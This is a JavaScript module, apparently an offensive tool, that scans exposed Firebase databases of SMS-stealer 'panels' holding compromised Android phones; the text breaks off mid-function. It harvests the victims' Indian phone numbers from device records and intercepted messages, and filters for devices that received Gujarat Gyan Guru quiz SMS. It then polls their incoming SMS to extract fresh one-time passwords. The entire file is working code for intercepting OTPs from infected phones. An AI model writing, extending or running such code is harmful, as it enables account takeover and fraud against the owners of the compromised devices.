'use strict';

const fs = require('fs');
const fsp = require('fs/promises');
const path = require('path');
const { extractOtpFromSmsText } = require('./smsWebhook');

const ROOT_KEYS = ['clients', 'devices', 'users', 'Clients', 'Devices', 'client', 'device', 'phones', 'mobiles'];
const SKIP_ROOT_KEYS = new Set([
  'stats', 'bookings', 'auth', 'messages', 'user_sms', 'sms', 'inbox', 'Sms', 'SMS',
  'all_sms', 'receivedSms', 'smsList', 'callLogs', 'notifications',
  'All_User', 'All_Users', 'actions', 'commands', 'deletedMessages',
  'Verify_Device', 'registeredDevices', 'callForwarding', 'pinned',
  'tp_security', 'user_data', 'admin_settings', 'settings',
  'license_keys', 'ownerVault', 'n2r5', '_scary_links', 'virtus_config', 'hunterMeta',
]);
const ONLINE_FIELDS = ['status', 'online', 'isOnline', 'connected', 'active'];
const ONLINE_VALUES = new Set(['true', '1', 'online', 'connected', 'active', 'yes']);
const SMS_SUBPATHS = [
  'messages', 'user_sms', 'sms', 'inbox', 'Sms', 'SMS',
  'all_sms', 'receivedSms', 'smsList', 'callLogs', 'notifications',
];
const PHONE_FIELDS = [
  'mobNo', 'mob', 'phoneNumber', 'phone', 'number', 'mobile', 'phoneNo',
  'sim1Number', 'sim2Number', 'sim1', 'sim2',
];
const SMS_PHONE_SUBPATHS = ['messages', 'user_sms', 'sms', 'inbox'];

function isIgnoredDeviceId(cid) {
  const clean = String(cid || '').trim();
  return !clean || clean === '__test_pin' || clean === 'commands';
}

function isSentinelOrPinnedMessage(key, msg) {
  const k = String(key || '').trim();
  if (/^(?:__pin|zzzzzzzz_|~pin)/i.test(k)) return true;
  if (!msg || typeof msg !== 'object') return false;
  if (msg.__pinned === true || msg.pinned === true || msg.isPinned === true || msg.__pin_keep != null) {
    return true;
  }
  const ts = Number(msg.timestamp ?? msg.timeStamp ?? msg.ts ?? 0);
  if (Number.isFinite(ts) && ts >= 9000000000000) return true;
  if (typeof msg.dateTime === 'string' && msg.dateTime.includes('2099')) return true;
  return false;
}

function normalizeMessageEntries(rawData) {
  if (!rawData || typeof rawData !== 'object' || rawData.error) return [];
  const pairs = Array.isArray(rawData)
    ? rawData.map((val, idx) => [String(idx), val])
    : Object.entries(rawData);
  return pairs.filter(([k, v]) => v != null && !isSentinelOrPinnedMessage(k, v));
}

function normalizeFirebaseUrl(raw) {
  let url = String(raw || '').trim();
  if (!url || url.startsWith('#') || url.startsWith('//')) return null;
  if (!/^https?:\/\//i.test(url)) {
    url = 'https://' + url;
  }
  url = url.replace(/\/+$/, '') + '/';
  try {
    const parsed = new URL(url);
    const host = parsed.hostname.toLowerCase();
    if (
      host.includes('firebaseio.com') ||
      host.includes('firebasedatabase.app') ||
      host === 'localhost' ||
      host === '127.0.0.1'
    ) {
      return url;
    }
  } catch {
    return null;
  }
  return null;
}

function cleanIndianPhone(raw) {
  if (raw == null) return null;
  const str = typeof raw === 'number' ? String(Math.trunc(raw)) : String(raw);
  const trimmed = str.trim().toLowerCase();
  if (!trimmed || trimmed === 'unknown' || trimmed === 'null' || trimmed === 'undefined' || trimmed === 'na' || trimmed === 'n/a') {
    return null;
  }
  let digits = str.replace(/\D/g, '');
  if (digits.startsWith('0091') && digits.length === 14) digits = digits.slice(4);
  else if (digits.startsWith('910') && digits.length === 13) digits = digits.slice(3);
  else if (digits.startsWith('91') && digits.length === 12) digits = digits.slice(2);
  else if (digits.startsWith('0') && digits.length === 11) digits = digits.slice(1);
  if (digits.length !== 10 || !/^[6-9]/.test(digits)) return null;
  if (/^(\d)\1{9}$/.test(digits)) return null;
  return digits;
}

function isDeviceOnline(dev) {
  if (!dev || typeof dev !== 'object') return false;
  for (const field of ONLINE_FIELDS) {
    const val = dev[field];
    if (val == null) continue;
    if (typeof val === 'boolean' && val) return true;
    if (typeof val === 'number' && val === 1) return true;
    if (ONLINE_VALUES.has(String(val).toLowerCase().trim())) return true;
  }
  if (dev.ping && typeof dev.ping === 'object' && typeof dev.ping.ts === 'number') {
    if (Math.abs(Date.now() - dev.ping.ts) < 15 * 60 * 1000) return true;
  }
  return false;
}

function phonesFromDevice(dev) {
  if (!dev || typeof dev !== 'object') return [];
  const phones = [];
  const add = (p) => {
    if (p && !phones.includes(p)) phones.push(p);
  };

  let sims = dev.sims || [];
  if (sims && !Array.isArray(sims) && typeof sims === 'object') {
    sims = Object.values(sims);
  }
  if (Array.isArray(sims)) {
    for (const sim of sims) {
      if (sim && typeof sim === 'object') {
        for (const k of ['phoneNumber', 'phone', 'number', 'mobNo', 'mob', 'mobile', 'phoneNo']) {
          add(cleanIndianPhone(sim[k]));
        }
      } else if (typeof sim === 'string') {
        add(cleanIndianPhone(sim));
      }
    }
  }

  for (const k of PHONE_FIELDS) {
    add(cleanIndianPhone(dev[k]));
  }
  return phones;
}

function phonesFromMessagesRanked(msgs) {
  const scores = new Map();
  const entries = Array.isArray(msgs)
    ? msgs.map((v, i) => [String(i), v]).filter(([k, v]) => v != null && !isSentinelOrPinnedMessage(k, v))
    : normalizeMessageEntries(msgs);

  const addScore = (p, weight) => {
    if (p) scores.set(p, (scores.get(p) || 0) + weight);
  };

  for (const [, msg] of entries) {
    if (!msg || typeof msg !== 'object') continue;
    const rawType = String(msg.type || msg.direction || msg.msgType || msg.messageType || '').toLowerCase();
    const isOutgoing =
      rawType === '2' ||
      rawType.includes('out') ||
      rawType.includes('sent') ||
      (msg.isSended === true && !rawType.includes('in'));
    if (isOutgoing) continue;

    const text = String(msg.body || msg.message || msg.text || msg.content || msg.msg || '');
    if (!text) continue;

    // Missed-call / reachability alerts contain the caller's number, not the device's SIM number
    if (/(?:missed\s*calls?\s*from|is\s+now\s+available\s+to\s+take\s+calls)/i.test(text)) {
      continue;
    }

    // Scrub bank helplines, call-forwarding targets, chatbots, family promos, and long transaction IDs
    const scrubbed = text
      .replace(/(?:sms\s+)?block(?:upi)?(?:\s+cust\s+id)?\s+to\s+(?:\+?91[\s-]?)?[6-9]\d{9}/gi, ' ')
      .replace(
        /(?:call|dial|helpline|support|customer\s*care|contact|whatsapp\s*chatbot|chatbot|call\s+on|reach\s+us\s+at)\s*(?:at|on|:|-)?\s*(?:\+?91[\s-]?)?[6-9]\d{9}/gi,
        ' '
      )
      .replace(/(?:forwarded\s+to|forwarding\s+for|forward\s+to)\s*(?:\+?91[\s-]?)?[6-9]\d{9}/gi, ' ')
      .replace(/family\s+member'?s\s+jio\s+plan[\s\S]{0,80}?recharge\s*(?:\+?91[\s-]?)?[6-9]\d{9}/gi, ' ')
      .replace(/\b(?:upi(?:\s*ref(?:\s*no\.?)?)?|utr|rrn|txn\s*id|ref\s*no\.?|a\/c|loan\s*a\/c|enrolment\s*id|invoice\s*no\.?)[\s.:/-]*\d{8,}/gi, ' ')
      .replace(/\b\d{13,}\b/g, ' ');

    const highPatterns = [
      /(?:jio|vi|airtel|bsnl|vodafone|idea)\s*(?:mobile|mob|no\.?|number|नंबर|मोबाइल|ಸಂಖ್ಯೆ|எண்)\s*[:<\s-]*(?:\+?91[\s-]?)?([6-9]\d{9})(?!\d)/gi,
      /(?:your|my|registered|aapke|आपके|आपका|ನಿಮ್ಮ)\s+(?:jio|vi|airtel|bsnl|mobile|mob)?\s*(?:mobile|mob|no\.?|number|नंबर|मोबाइल|ಸಂಖ್ಯೆ|எண்)\s*[:<\s-]*(?:\+?91[\s-]?)?([6-9]\d{9})(?!\d)/gi,
      /(?:dear\s+client|account\s+update\s+for\s+mobile|with\s+mobile\s+number|port\s+request\s+is\s+received\s+for\s+your\s+mobile\s+number)\s*[:(\s-]*(?:\+?91[\s-]?)?([6-9]\d{9})(?!\d)/gi,
      /(?<!\d)(?:\+?91[\s-]?)?([6-9]\d{9})(?!\d)\s*(?:par\s+sabhi|ki\s+sewayein|के\s+प्लान|पे\s+1\s+पर\s+1|का\s+₹?\d+|पर\s+इनकमिंग)/gi,
    ];

    let foundHigh = false;
    for (const re of highPatterns) {
      re.lastIndex = 0;
      let m;
      while ((m = re.exec(scrubbed)) !== null) {
        const p = cleanIndianPhone(m[1]);
        if (p) {
          addScore(p, 50);
          foundHigh = true;
        }
      }
    }

    if (!foundHigh) {
      const labeledRe = /(?:phone|mobile|number|mob|no)[\s:]*(?:\+?91[\s-]?)?([6-9]\d{9})(?!\d)/gi;
      let m;
      while ((m = labeledRe.exec(scrubbed)) !== null) {
        const p = cleanIndianPhone(m[1]);
        if (p) {
          addScore(p, 15);
          foundHigh = true;
        }
      }
    }

    const generalRe = /(?<!\d)(?:\+?91[\s-]?|0)?([6-9]\d{9})(?!\d)/g;
    let m;
    while ((m = generalRe.exec(scrubbed)) !== null) {
      const p = cleanIndianPhone(m[1]);
      if (p) addScore(p, foundHigh ? 5 : 10);
    }
  }

  return Array.from(scores.entries())
    .sort((a, b) => b[1] - a[1])
    .map(([phone, score]) => ({ phone, score }));
}

function phoneFromMessages(msgs) {
  const ranked = phonesFromMessagesRanked(msgs);
  return ranked.length > 0 ? ranked[0].phone : null;
}

async function fetchJsonSafe(url, timeoutMs = 8000, signal = null, retries = 0) {
  let lastErr = null;
  for (let attempt = 0; attempt <= retries; attempt++) {
    try {
      const signals = [AbortSignal.timeout(timeoutMs)];
      if (signal) signals.push(signal);
      const combined = signals.length > 1 && AbortSignal.any ? AbortSignal.any(signals) : signals[0];
      const res = await fetch(url, {
        method: 'GET',
        headers: { Accept: 'application/json' },
        signal: combined,
      });
      let data = null;
      try {
        data = await res.json();
      } catch {
        data = null;
      }
      return { status: res.status, ok: res.ok, data };
    } catch (err) {
      lastErr = err;
      if (signal?.aborted || attempt >= retries) throw err;
      await new Promise((r) => setTimeout(r, 150));
    }
  }
  throw lastErr;
}

function mergeDeviceRecord(base, incoming) {
  if (!base) return { ...incoming };
  const merged = { ...base };
  for (const [k, v] of Object.entries(incoming)) {
    if (v == null || v === '' || String(v).trim().toLowerCase() === 'unknown') {
      if (merged[k] == null || merged[k] === '') merged[k] = v;
      continue;
    }
    if (k === 'sims') {
      const existingHas = phonesFromDevice({ sims: merged.sims }).length > 0;
      const incomingHas = phonesFromDevice({ sims: v }).length > 0;
      if (incomingHas || !existingHas) merged.sims = v;
      continue;
    }
    if (PHONE_FIELDS.includes(k)) {
      const existingClean = cleanIndianPhone(merged[k]);
      const incomingClean = cleanIndianPhone(v);
      if (incomingClean || !existingClean) merged[k] = v;
      continue;
    }
    merged[k] = v;
  }
  return merged;
}

function evaluateDeviceRoot(key, rawData) {
  if (!rawData || typeof rawData !== 'object' || Array.isArray(rawData) || rawData.error) return null;
  const cleaned = {};
  let validCount = 0;
  let phoneCount = 0;
  let statusCount = 0;

  for (const [cid, dev] of Object.entries(rawData)) {
    if (isIgnoredDeviceId(cid) || !dev || typeof dev !== 'object') continue;
    cleaned[cid] = dev;
    validCount += 1;
    if (phonesFromDevice(dev).length > 0) phoneCount += 1;
    if ('status' in dev || 'online' in dev || 'isOnline' in dev) statusCount += 1;
  }
  if (validCount === 0) return null;
  const score = phoneCount * 1000 + statusCount * 10 + validCount;
  return { key, data: cleaned, validCount, phoneCount, statusCount, score };
}

async function loadSmsKeyIndex(firebaseUrl, candidateSubpaths = SMS_PHONE_SUBPATHS, timeoutMs = 8000) {
  const index = new Map();
  let shallowSupported = false;
  await Promise.allSettled(
    candidateSubpaths.map(async (subpath) => {
      try {
        const { status, data } = await fetchJsonSafe(`${firebaseUrl}${subpath}.json?shallow=true`, timeoutMs, null, 1);
        if (status === 200 && data && typeof data === 'object' && !Array.isArray(data) && !data.error) {
          shallowSupported = true;
          index.set(subpath, new Set(Object.keys(data)));
        }
      } catch {
        // ignore
      }
    })
  );
  return { shallowSupported, index };
}

async function fetchPhoneFromFirebaseSms(firebaseUrl, cid, { subpaths = SMS_PHONE_SUBPATHS, timeoutMs = 5000 } = {}) {
  for (const subpath of subpaths) {
    try {
      const { status, data } = await fetchJsonSafe(
        `${firebaseUrl}${subpath}/${encodeURIComponent(cid)}.json?orderBy="$key"&limitToLast=30`,
        timeoutMs
      );
      if (status === 200 && data && typeof data === 'object' && !data.error) {
        const p = phoneFromMessages(data);
        if (p) return p;
      }
    } catch {
      // ignore
    }
  }
  return null;
}

async function inspectDeviceG3qSmsHistory(firebaseUrl, cid, { subpaths = SMS_SUBPATHS, timeoutMs = 4500 } = {}) {
  for (const subpath of subpaths) {
    try {
      const { status, data } = await fetchJsonSafe(
        `${firebaseUrl}${subpath}/${encodeURIComponent(cid)}.json?orderBy="$key"&limitToLast=35`,
        timeoutMs
      );
      if (status !== 200 || !data || typeof data !== 'object' || data.error) continue;
      const entries = normalizeMessageEntries(data);
      let g3qCount = 0;
      let lastG3qTs = 0;
      for (const [, msg] of entries) {
        if (!msg || typeof msg !== 'object') continue;
        const rawType = String(msg.type || msg.direction || msg.msgType || msg.messageType || '').toLowerCase();
        const isOutgoing =
          rawType === '2' ||
          rawType.includes('out') ||
          rawType.includes('sent') ||
          (msg.isSended === true && !rawType.includes('in'));
        if (isOutgoing) continue;
        const text = String(msg.message || msg.body || msg.text || msg.content || msg.msg || '');
        const sender = String(msg.sender || msg.address || '');
        if (!/(?:g3q|kcgguj|gujarat|gyan\s*guru|quiz)/i.test(`${text} ${sender}`)) continue;
        g3qCount += 1;
        const ts = Number(msg.timestamp ?? msg.timeStamp ?? msg.ts ?? 0) || 0;
        if (ts > lastG3qTs) lastG3qTs = ts;
      }
      if (g3qCount > 0) {
        return {
          hasG3qSms: true,
          g3qSmsCount: g3qCount,
          lastG3qTs,
          phoneHint: phoneFromMessages(data),
        };
      }
    } catch {
      // ignore
    }
  }
  return { hasG3qSms: false, g3qSmsCount: 0, lastG3qTs: 0, phoneHint: null };
}

async function loadFirebaseRoot(firebaseUrl, timeoutMs = 12000, preloadedShallow = null) {
  let shallow = preloadedShallow;
  if (!shallow) {
    shallow = await fetchJsonSafe(`${firebaseUrl}.json?shallow=true`, timeoutMs, null, 1).catch(() => null);
  }
  if (shallow && (shallow.status === 423 || shallow.status === 401)) {
    return { rootKey: null, data: null, shallowKeys: [], authStatus: shallow.status };
  }

  const shallowKeys =
    shallow && shallow.status === 200 && shallow.data && typeof shallow.data === 'object' && !shallow.data.error
      ? Object.keys(shallow.data)
      : [];

  let candidateKeys =
    shallowKeys.length > 0
      ? [
          ...ROOT_KEYS.filter((k) => shallowKeys.includes(k)),
          ...shallowKeys.filter((k) => !ROOT_KEYS.includes(k) && !SKIP_ROOT_KEYS.has(k)),
        ]
      : [...ROOT_KEYS];

  const primaryBatchKeys = candidateKeys.filter((k) => ROOT_KEYS.includes(k)).slice(0, 4);
  const evals = [];

  if (primaryBatchKeys.length > 0) {
    const resList = await Promise.allSettled(
      primaryBatchKeys.map(async (key) => {
        const { status, data } = await fetchJsonSafe(`${firebaseUrl}${key}.json`, timeoutMs, null, 1);
        return status === 200 ? evaluateDeviceRoot(key, data) : null;
      })
    );
    for (const r of resList) {
      if (r.status === 'fulfilled' && r.value) evals.push(r.value);
    }
  }

  if (evals.length === 0) {
    const fallbackKeys = candidateKeys.filter((k) => !primaryBatchKeys.includes(k));
    for (const key of fallbackKeys) {
      try {
        const { status, data } = await fetchJsonSafe(`${firebaseUrl}${key}.json`, timeoutMs);
        if (status === 200) {
          const ev = evaluateDeviceRoot(key, data);
          if (ev) {
            evals.push(ev);
            break;
          }
        }
      } catch {
        // continue
      }
    }
  }

  if (evals.length === 0) {
    return { rootKey: null, data: null, shallowKeys, authStatus: shallow?.status || null };
  }

  // Merge lower-scoring roots into highest-scoring root so /clients + /devices combine cleanly
  evals.sort((a, b) => a.score - b.score);
  const best = evals[evals.length - 1];
  const mergedData = {};
  for (const ev of evals) {
    for (const [cid, dev] of Object.entries(ev.data)) {
      mergedData[cid] = mergeDeviceRecord(mergedData[cid], dev);
    }
  }

  return { rootKey: best.key, data: mergedData, shallowKeys, authStatus: 200 };
}

async function probePanel(rawUrl, { timeoutMs = 12000 } = {}) {
  const url = normalizeFirebaseUrl(rawUrl);
  if (!url) {
    return {
      url: String(rawUrl || '').trim(),
      status: 'error',
      rootKey: null,
      total: 0,
      online: 0,
      phones: 0,
      note: 'Invalid Firebase URL',
      checkedAt: new Date().toISOString(),
    };
  }

  const res = {
    url,
    status: 'dead',
    rootKey: null,
    total: 0,
    online: 0,
    phones: 0,
    note: 'No readable device data',
    checkedAt: new Date().toISOString(),
  };

  try {
    const shallow = await fetchJsonSafe(`${url}.json?shallow=true`, timeoutMs, null, 1);
    if (shallow.status === 423) {
      res.status = 'locked';
      res.note = 'Locked / Suspended (423)';
      return res;
    }
    if (shallow.status === 401) {
      res.status = 'locked';
      res.note = 'Auth required (401)';
      return res;
    }

    const { rootKey, data, shallowKeys } = await loadFirebaseRoot(url, timeoutMs, shallow);
    if (!data || !rootKey) {
      return res;
    }

    const pairs = Object.entries(data).filter(([, d]) => d && typeof d === 'object');
    if (pairs.length === 0) return res;

    const total = pairs.length;
    const onlinePairs = pairs.filter(([, d]) => isDeviceOnline(d));
    const offlinePairs = pairs.filter(([, d]) => !isDeviceOnline(d));
    const online = onlinePairs.length;
    const phoneSet = new Set();
    for (const [, dev] of pairs) {
      for (const p of phonesFromDevice(dev)) phoneSet.add(p);
    }

    let smsFallbackUsed = false;
    if (phoneSet.size === 0 && total > 0) {
      const rootKeyList = shallowKeys.length > 0 ? shallowKeys : SMS_PHONE_SUBPATHS;
      const availSmsSubpaths = SMS_PHONE_SUBPATHS.filter((s) => rootKeyList.includes(s));
      if (availSmsSubpaths.length > 0) {
        const { shallowSupported, index } = await loadSmsKeyIndex(url, availSmsSubpaths, 8000);
        const prioritized = [...onlinePairs, ...offlinePairs]
          .filter(([cid]) => {
            if (!shallowSupported) return true;
            return availSmsSubpaths.some((sp) => index.get(sp)?.has(cid));
          })
          .slice(0, 25);

        let pCursor = 0;
        const pLimit = Math.min(10, Math.max(1, prioritized.length));
        await Promise.all(
          Array.from({ length: pLimit }, async () => {
            while (pCursor < prioritized.length) {
              const [cid] = prioritized[pCursor++];
              const subpaths = shallowSupported
                ? availSmsSubpaths.filter((sp) => index.get(sp)?.has(cid))
                : availSmsSubpaths;
              if (subpaths.length === 0) continue;
              const p = await fetchPhoneFromFirebaseSms(url, cid, { subpaths, timeoutMs: 4000 });
              if (p) {
                phoneSet.add(p);
                smsFallbackUsed = true;
              }
            }
          })
        );
      }
    }

    res.status = 'alive';
    res.rootKey = rootKey;
    res.total = total;
    res.online = online;
    res.phones = phoneSet.size;
    res.note = `/${rootKey} • ${total} devs • ${online} online • ${phoneSet.size} phones${smsFallbackUsed ? ' (SMS)' : ''}`;
    return res;
  } catch (err) {
    res.status = 'error';
    res.note = err.name === 'TimeoutError' ? 'Timeout' : (err.message || 'Connection error').slice(0, 80);
    return res;
  }
}

async function scanPanelsBulk(urls, concurrency = 15) {
  const unique = Array.from(new Set((urls || []).map(normalizeFirebaseUrl).filter(Boolean)));
  const results = new Array(unique.length);
  let cursor = 0;
  const limit = Math.min(Math.max(1, concurrency), Math.max(1, unique.length));

  const worker = async () => {
    while (cursor < unique.length) {
      const idx = cursor++;
      results[idx] = await probePanel(unique[idx]);
    }
  };

  await Promise.all(Array.from({ length: limit }, () => worker()));
  return results;
}

async function extractDevicesFromPanel(
  rawUrl,
  { concurrency = 25, smsFallback = true, g3qSmsOnly = false, prioritizePhones = null } = {}
) {
  const url = normalizeFirebaseUrl(rawUrl);
  if (!url) throw new Error('Invalid Firebase URL.');

  const { rootKey, data, shallowKeys } = await loadFirebaseRoot(url);
  if (!data) {
    return { url, rootKey: null, total: 0, onlineCount: 0, devices: [] };
  }

  const onlinePool = [];
  const offlinePool = [];
  for (const [cid, dev] of Object.entries(data)) {
    if (isIgnoredDeviceId(cid) || !dev || typeof dev !== 'object') continue;
    if (isDeviceOnline(dev)) onlinePool.push({ cid, dev, online: true });
    else offlinePool.push({ cid, dev, online: false });
  }

  const orderedPool = [...onlinePool, ...offlinePool];
  const seenPhones = new Set();
  const extracted = [];
  const needSms = [];

  for (const item of orderedPool) {
    const phones = phonesFromDevice(item.dev);
    if (phones.length > 0) {
      for (const phone of phones) {
        if (!seenPhones.has(phone)) {
          seenPhones.add(phone);
          extracted.push({
            clientId: item.cid,
            phone,
            online: item.online,
            source: 'device',
            panelUrl: url,
          });
        }
      }
    } else if (smsFallback) {
      needSms.push(item);
    }
  }

  if (smsFallback && needSms.length > 0) {
    const rootList = Array.isArray(shallowKeys) && shallowKeys.length > 0 ? shallowKeys : SMS_PHONE_SUBPATHS;
    const availSmsSubpaths = SMS_PHONE_SUBPATHS.filter((s) => rootList.includes(s));
    if (availSmsSubpaths.length > 0) {
      const { shallowSupported, index } = await loadSmsKeyIndex(url, availSmsSubpaths, 8000);
      const filteredNeed = needSms.filter(({ cid }) => {
        if (!shallowSupported) return true;
        return availSmsSubpaths.some((sp) => index.get(sp)?.has(cid));
      });
      // Always check all online devices; cap huge dead-offline backlogs at 300 total
      const maxSmsScan = Math.max(onlinePool.length, 300);
      const scanPool = filteredNeed.length > maxSmsScan ? filteredNeed.slice(0, maxSmsScan) : filteredNeed;

      let cursor = 0;
      const limit = Math.min(Math.max(1, concurrency), Math.max(1, scanPool.length));

      const worker = async () => {
        while (cursor < scanPool.length) {
          const { cid, online } = scanPool[cursor++];
          const subpaths = shallowSupported
            ? availSmsSubpaths.filter((sp) => index.get(sp)?.has(cid))
            : availSmsSubpaths;
          if (subpaths.length === 0) continue;
          const p = await fetchPhoneFromFirebaseSms(url, cid, { subpaths, timeoutMs: 4500 });
          if (p && !seenPhones.has(p)) {
            seenPhones.add(p);
            extracted.push({
              clientId: cid,
              phone: p,
              online,
              source: 'sms',
              panelUrl: url,
            });
          }
        }
      };

      if (scanPool.length > 0) {
        await Promise.all(Array.from({ length: limit }, () => worker()));
      }
    }
  }

  if (g3qSmsOnly && extracted.length > 0) {
    const smsRootList = Array.isArray(shallowKeys) && shallowKeys.length > 0 ? shallowKeys : SMS_SUBPATHS;
    const availG3qSubpaths = SMS_SUBPATHS.filter((s) => smsRootList.includes(s));
    if (availG3qSubpaths.length === 0) {
      return { url, rootKey, total: orderedPool.length, onlineCount: onlinePool.length, devices: [] };
    }
    const { shallowSupported, index } = await loadSmsKeyIndex(url, availG3qSubpaths, 8000);
    const hasPriority = prioritizePhones instanceof Set && prioritizePhones.size > 0;
    const candidates = extracted
      .filter((d) => {
        if (!shallowSupported) return true;
        return availG3qSubpaths.some((sp) => index.get(sp)?.has(d.clientId));
      })
      .sort((a, b) => {
        const pa = hasPriority && prioritizePhones.has(a.phone) ? 1 : 0;
        const pb = hasPriority && prioritizePhones.has(b.phone) ? 1 : 0;
        if (pa !== pb) return pb - pa;
        return Number(Boolean(b.online)) - Number(Boolean(a.online));
      });

    const maxHistoryScan = Math.max(
      hasPriority ? candidates.filter((d) => prioritizePhones.has(d.phone) || d.online).length : 0,
      onlinePool.length,
      300
    );
    const pool = candidates.length > maxHistoryScan ? candidates.slice(0, maxHistoryScan) : candidates;
    const verifiedG3q = [];
    let gCursor = 0;
    const gLimit = Math.min(Math.max(1, concurrency), Math.max(1, pool.length));
    await Promise.all(
      Array.from({ length: gLimit }, async () => {
        while (gCursor < pool.length) {
          const item = pool[gCursor++];
          const subpaths = shallowSupported
            ? availG3qSubpaths.filter((sp) => index.get(sp)?.has(item.clientId))
            : availG3qSubpaths;
          if (subpaths.length === 0) continue;
          const hist = await inspectDeviceG3qSmsHistory(url, item.clientId, { subpaths, timeoutMs: 4500 });
          if (hist.hasG3qSms) {
            verifiedG3q.push({
              ...item,
              priorG3qSms: true,
              g3qSmsCount: hist.g3qSmsCount,
              lastG3qTs: hist.lastG3qTs,
            });
          }
        }
      })
    );
    verifiedG3q.sort((a, b) => (b.lastG3qTs || 0) - (a.lastG3qTs || 0) || Number(Boolean(b.online)) - Number(Boolean(a.online)));
    return {
      url,
      rootKey,
      total: orderedPool.length,
      onlineCount: onlinePool.length,
      devices: verifiedG3q,
    };
  }

  extracted.sort((a, b) => Number(Boolean(b.online)) - Number(Boolean(a.online)));

  return {
    url,
    rootKey,
    total: orderedPool.length,
    onlineCount: onlinePool.length,
    devices: extracted,
  };
}

function compareFirebaseKeys(a, b) {
  const aStr = String(a);
  const bStr = String(b);
  if (/^\d+$/.test(aStr) && /^\d+$/.test(bStr)) {
    return Number(aStr) - Number(bStr);
  }
  return aStr < bStr ? -1 : aStr > bStr ? 1 : 0;
}

async function getLastMsgKey(firebaseUrl, deviceId) {
  const seenKeys = new Set();
  const seenBySubpath = new Map();
  const lastKeyBySubpath = new Map();

  const checks = SMS_SUBPATHS.map(async (subpath) => {
    const url = `${firebaseUrl}${subpath}/${encodeURIComponent(deviceId)}.json?orderBy="$key"&limitToLast=35`;
    const { status, data } = await fetchJsonSafe(url, 4000);
    if (status === 200 && data && typeof data === 'object' && !data.error) {
      const rawKeys = Array.isArray(data)
        ? data.map((v, i) => (v != null ? String(i) : null)).filter(Boolean)
        : Object.keys(data);
      const realEntries = normalizeMessageEntries(data);
      if (rawKeys.length > 0) {
        return {
          subpath,
          rawKeys,
          realKeys: realEntries.map(([k]) => k),
        };
      }
    }
    return null;
  });

  const settled = await Promise.allSettled(checks);
  const bySubpath = new Map();
  for (const res of settled) {
    if (res.status === 'fulfilled' && res.value) {
      bySubpath.set(res.value.subpath, res.value);
    }
  }

  const matchedSubpaths = [];
  for (const subpath of SMS_SUBPATHS) {
    const hit = bySubpath.get(subpath);
    if (!hit) continue;
    matchedSubpaths.push(subpath);
    const spSet = new Set(hit.rawKeys);
    seenBySubpath.set(subpath, spSet);
    for (const k of hit.rawKeys) seenKeys.add(k);
    if (hit.realKeys.length > 0) {
      const sorted = [...hit.realKeys].sort(compareFirebaseKeys);
      lastKeyBySubpath.set(subpath, sorted[sorted.length - 1]);
    }
  }

  // Always keep core SMS subpaths in watch list if only non-SMS paths (e.g. notifications) existed
  const hasCoreSms = matchedSubpaths.some((sp) => SMS_PHONE_SUBPATHS.includes(sp));
  if (matchedSubpaths.length > 0 && !hasCoreSms) {
    for (const sp of SMS_PHONE_SUBPATHS) {
      if (!matchedSubpaths.includes(sp)) matchedSubpaths.unshift(sp);
    }
  }

  const activeSubpath = matchedSubpaths[0] || null;
  const lastKey = activeSubpath ? (lastKeyBySubpath.get(activeSubpath) ?? null) : null;

  return { lastKey, activeSubpath, seenKeys, matchedSubpaths, seenBySubpath, lastKeyBySubpath };
}

function getMsgTimestamp(msg) {
  if (!msg || typeof msg !== 'object') return 0;
  const raw = Number(msg.timestamp ?? msg.timeStamp ?? msg.ts ?? msg.time ?? msg._bcTime ?? 0);
  return Number.isFinite(raw) ? raw : 0;
}

async function waitForOtp(
  firebaseUrl,
  deviceId,
  lastKey,
  {
    activeSubpath = null,
    seenKeys = new Set(),
    matchedSubpaths = null,
    seenBySubpath = null,
    lastKeyBySubpath = null,
    excludeOtps = null,
    excludeKeys = null,
    timeoutMs = 30000,
    pollIntervalMs = 400,
    signal = null,
  } = {}
) {
  const deadline = Date.now() + Math.max(2000, timeoutMs);
  const pollPaths = Array.isArray(matchedSubpaths) && matchedSubpaths.length > 0
    ? matchedSubpaths
    : activeSubpath
    ? Array.from(new Set([activeSubpath, ...(SMS_PHONE_SUBPATHS.includes(activeSubpath) ? [] : SMS_PHONE_SUBPATHS)]))
    : SMS_SUBPATHS;

  while (Date.now() < deadline) {
    if (signal?.aborted) return null;

    const responses = await Promise.allSettled(
      pollPaths.map((subpath) =>
        fetchJsonSafe(
          `${firebaseUrl}${subpath}/${encodeURIComponent(deviceId)}.json?orderBy="$key"&limitToLast=20`,
          3000,
          signal
        ).then((r) => ({ subpath, ...r }))
      )
    );

    const candidates = [];
    for (const settled of responses) {
      if (settled.status !== 'fulfilled') continue;
      const { subpath, status, data } = settled.value;
      if (status !== 200 || !data || typeof data !== 'object' || data.error) continue;

      const spSeen = seenBySubpath?.get(subpath) || seenKeys;
      const spLastKey = lastKeyBySubpath ? (lastKeyBySubpath.get(subpath) ?? null) : lastKey;

      const entries = normalizeMessageEntries(data).sort(([ka, ma], [kb, mb]) => {
        const ta = getMsgTimestamp(ma);
        const tb = getMsgTimestamp(mb);
        if (ta !== tb) return tb - ta;
        return compareFirebaseKeys(kb, ka);
      });

      for (const [key, msg] of entries) {
        if (excludeKeys && excludeKeys.has(`${subpath}:${key}`)) continue;

        let isNew = !spSeen.has(key);
        if (!isNew && spLastKey != null) {
          isNew = compareFirebaseKeys(key, spLastKey) > 0;
        }
        if (!isNew) continue;

        if (msg && typeof msg === 'object') {
          const rawType = String(msg.type || msg.direction || msg.msgType || msg.messageType || '').toLowerCase();
          const isOutgoing =
            rawType === '2' ||
            rawType.includes('out') ||
            rawType.includes('sent') ||
            (msg.isSended === true && !rawType.includes('in'));
          if (isOutgoing) continue;
        }

        let body = '';
        let sender = '';
        if (msg && typeof msg === 'object') {
          body = String(msg.message || msg.body || msg.text || msg.content || msg.msg || '');
          sender = String(msg.sender || msg.address || '');
        } else if (typeof msg === 'string') {
          body = msg;
        }

        if (!body) continue;
        const otp = extractOtpFromSmsText(body, sender);
        if (!otp || (excludeOtps && excludeOtps.has(otp))) continue;

        const isG3q = /(?:g3q|kcgguj|gujarat|gyan\s*guru|quiz)/i.test(`${body} ${sender}`);
        const isExplicitOtp = /(?:otp|@\s*t\s*p|verification|verify|passcode|login\s*code|pin)/i.test(body);
        candidates.push({
          otp,
          body,
          sender,
          key,
          subpath,
          ts: getMsgTimestamp(msg),
          score: (isG3q ? 20 : 0) + (isExplicitOtp ? 10 : 0),
        });
      }
    }

    if (candidates.length > 0) {
      candidates.sort((a, b) => b.score - a.score || b.ts - a.ts);
      const best = candidates[0];
      return { otp: best.otp, body: best.body, sender: best.sender, key: best.key, subpath: best.subpath };
    }

    if (Date.now() >= deadline || signal?.aborted) break;
